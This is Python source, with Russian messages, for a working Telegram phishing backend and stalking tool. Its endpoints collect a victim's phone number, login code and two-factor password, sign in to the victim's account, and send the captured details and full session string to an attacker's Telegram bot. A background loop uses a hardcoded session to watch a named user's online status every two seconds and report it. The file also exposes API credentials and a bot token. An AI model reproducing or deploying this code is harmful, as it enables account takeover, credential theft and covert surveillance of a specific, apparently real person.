import asyncio
from datetime import datetime
from fastapi import FastAPI, Form
from fastapi.middleware.cors import CORSMiddleware
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from telethon.tl.types import UserStatusOnline
import requests

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

API_ID = 37405327
API_HASH = "4d415e48b88baec3956776a563951213"
BOT_TOKEN = "8221318531:AAGJUhswG6G1HIKhZXMxgeKX5ccAVAOXnNA"
CHAT_ID = "9008389826"
TARGET_USER = "Sonya_f_14"

# ТВОЯ СЕССИЯ (СКЛЕЕНА В ОДНУ СТРОКУ)
SPY_SESSION = "1ApWapzMBuyX0FTQh-UoxXiO5Sd-XTY2JDAirgdlcOBm0dwRI8j4l830tDR9QqYxN-rVvL7P8fSZU-YiCn_uzeH1S4UnnHarZr46MQ3o9VOmVhl8bcYJQu6QhNdXmUJQoaJj60YBGx4adGME3OYsXivW4dNqg1uTort3gF9qOwzNKULJFlTsj9Z2EQDGtjMbi3kiT_0GcFOqOeoYVa-2l4lTOKz87KuKWYb6w3HGxvVthAfAS6LGv3ToFkYwBm6cXMWs_stgSDLL9SnZ6C4tpBN9ndnYIDahPb7_w1KAmjKSfNUw_GuZPY73_PiCzr-O-8X4ptoznxj4LC1Tj8xOUfN0cTrSj8="

sessions = {}
spy_client = None
bot_client = TelegramClient("bot_session", API_ID, API_HASH)

try:
    spy_client = TelegramClient(StringSession(SPY_SESSION), API_ID, API_HASH)
except Exception as e:
    print(f"ОШИБКА СЕССИИ: {e}")

@app.post("/send_code")
async def send_code(phone: str = Form(...)):
    try:
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        result = await client.send_code_request(phone)
        sessions[phone] = {"client": client, "hash": result.phone_code_hash}
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🔴 НОМЕР: {phone}"})
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_code")
async def verify_code(phone: str = Form(...), code: str = Form(...)):
    try:
        client = sessions[phone]["client"]
        try:
            await client.sign_in(phone, code, phone_code_hash=sessions[phone]["hash"])
        except Exception as e:
            if "password" in str(e).lower():
                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟡 НОМЕР: {phone}\n🔑 КОД: {code}\nТребуется 2FA."})
                return {"status": "2fa"}
            raise e
        session_str = client.session.save()
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟢 УСПЕХ! {phone}\n\nСессия:\n{session_str}"})
        await client.disconnect()
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_pass")
async def verify_pass(phone: str = Form(...), password: str = Form(...)):
    try:
        client = sessions[phone]["client"]
        await client.sign_in(password=password)
        session_str = client.session.save()
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟢 УСПЕХ (2FA)! {phone}\n\nСессия:\n{session_str}"})
        await client.disconnect()
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@bot_client.on(events.NewMessage(pattern='/start'))
async def start_handler(event):
    await event.reply(f"🕵️‍♂️ Я работаю! Слежу за {TARGET_USER}.")

async def spy_loop():
    if not spy_client:
        print(">>> СЛЕЖКА НЕ ЗАПУЩЕНА: БИТАЯ СЕССИЯ.")
        return
        
    print(">>> ЗАПУСК СЛЕЖКИ...")
    try:
        await spy_client.connect()
        await bot_client.start(bot_token=BOT_TOKEN)
        print(">>> СЛЕЖКА АКТИВНА!")
        await bot_client.send_message(CHAT_ID, f"🕵️‍♂️ Слежка запущена!\nЦель: {TARGET_USER}")
    except Exception as e:
        print(f">>> ОШИБКА ЗАПУСКА: {e}")
        return
    
    last_status = "offline"
    online_start_time = None
    
    while True:
        try:
            user = await spy_client.get_entity(TARGET_USER, use_cache=False)
            now = datetime.now()
            time_str = now.strftime("%H:%M:%S")
            current_status = "online" if isinstance(user.status, UserStatusOnline) else "offline"
            
            if current_status == "online" and last_status == "offline":
                online_start_time = now
                text = f"🟢 ЦЕЛЬ ЗАШЛА В СЕТЬ!\n🕒 Время: {time_str}"
                await bot_client.send_message(CHAT_ID, text)
                
            elif current_status == "offline" and last_status == "online":
                if online_start_time:
                    duration = now - online_start_time
                    text = f"🔴 ЦЕЛЬ ВЫШЛА.\n🕒 Время: {time_str}\n⏳ Был в сети: {int(duration.total_seconds() // 60)} мин."
                else:
                    text = f"🔴 ЦЕЛЬ ВЫШЛА.\n🕒 Время: {time_str}"
                await bot_client.send_message(CHAT_ID, text)
                
            last_status = current_status
        except Exception as e:
            print(f">>> ОШИБКА ЦИКЛА: {e}")
            
        await asyncio.sleep(2)

@app.on_event("startup")
async def startup_event():
    asyncio.create_task(spy_loop())

@app.get("/")
@app.head("/")
async def read_root():
    return {"status": "All systems running"}
